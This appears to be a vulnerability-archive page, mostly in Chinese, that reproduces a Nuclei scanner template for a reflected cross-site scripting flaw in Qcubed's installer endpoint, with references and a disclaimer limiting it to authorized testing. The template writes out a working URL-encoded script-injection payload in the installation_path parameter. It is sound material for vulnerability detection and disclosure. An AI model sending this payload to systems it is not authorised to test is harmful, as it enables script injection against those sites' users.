---
title: 'qcubed-xss: Qcubed - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Qcubed
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qcubed-xss.yaml
biupoc_url: https://poc.biu.life/ti/H7oTGuc2wbTLe7bfmHMhZdfxSX3dHI7E8GI_9ZIHYiCEKuCFb0s4zibbLXFUrt18BngqTyYINXHpp5shPA
references:
- https://nvd.nist.gov/vuln/detail/CVE-2020-24912
- https://pentest.ait.ac.at/security-advisory/qcubed-cross-site-scripting/
- https://tech.feedyourhead.at/content/QCubed-Cross-Site-Scripting-CVE-2020-24912
- https://seclists.org/fulldisclosure/2021/Mar/30
- https://security.snyk.io/vuln/SNYK-PHP-QCUBEDQCUBED-1082850
- https://github.com/advisories/GHSA-xj4v-gp4q-h6qq
- https://www.qcubed.eu/vendor/qcubed-4/application/assets/php/examples/basic_qform/xss.php
- https://scanrepeat.com/vulnerability-database/qcubed-cross-site-scripting
- https://app.opencve.io/cve/?vendor=qcubed
---

# qcubed-xss: Qcubed - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H7oTGuc2wbTLe7bfmHMhZdfxSX3dHI7E8GI_9ZIHYiCEKuCFb0s4zibbLXFUrt18BngqTyYINXHpp5shPA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Qcubed
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Qcubed contains a cross-site scripting vulnerability which allows a remote attacker to inject arbitrary JavaScript via the /assets/php/_devtools/installer/step_2.php endpoint and the installation_path parameter.

## PoC

```yaml
id: qcubed-xss

info:
  name: Qcubed - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: Qcubed contains a cross-site scripting vulnerability which allows a remote attacker to inject arbitrary JavaScript via the /assets/php/_devtools/installer/step_2.php endpoint and the installation_path parameter.
  reference:
    - https://github.com/qcubed/qcubed/issues/1230
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: xss,qcubed,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/assets/php/_devtools/installer/step_2.php?installation_path=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"
      - "{{BaseURL}}/qcubed/assets/php/_devtools/installer/step_2.php?installation_path=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '</script><script>alert(document.domain)</script>'
        part: body

      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - text/html
# digest: 490a004630440220615e1c55aa23bb66141147da3422c1ce7b8b72d641a40b0d9672a2fd54f840fe022007bbf94dc688dcb4039ee1c02d3e2d1c2b1e06c794d169f3797c1f436fe1da20:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qcubed-xss-qcubed-cross-site-scripting.yaml`](../../pocs/2025/2025_qcubed-xss-qcubed-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qcubed-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-24912
- https://pentest.ait.ac.at/security-advisory/qcubed-cross-site-scripting/
- https://tech.feedyourhead.at/content/QCubed-Cross-Site-Scripting-CVE-2020-24912
- https://seclists.org/fulldisclosure/2021/Mar/30
- https://security.snyk.io/vuln/SNYK-PHP-QCUBEDQCUBED-1082850
- https://github.com/advisories/GHSA-xj4v-gp4q-h6qq
- https://www.qcubed.eu/vendor/qcubed-4/application/assets/php/examples/basic_qform/xss.php
- https://scanrepeat.com/vulnerability-database/qcubed-cross-site-scripting
- https://app.opencve.io/cve/?vendor=qcubed
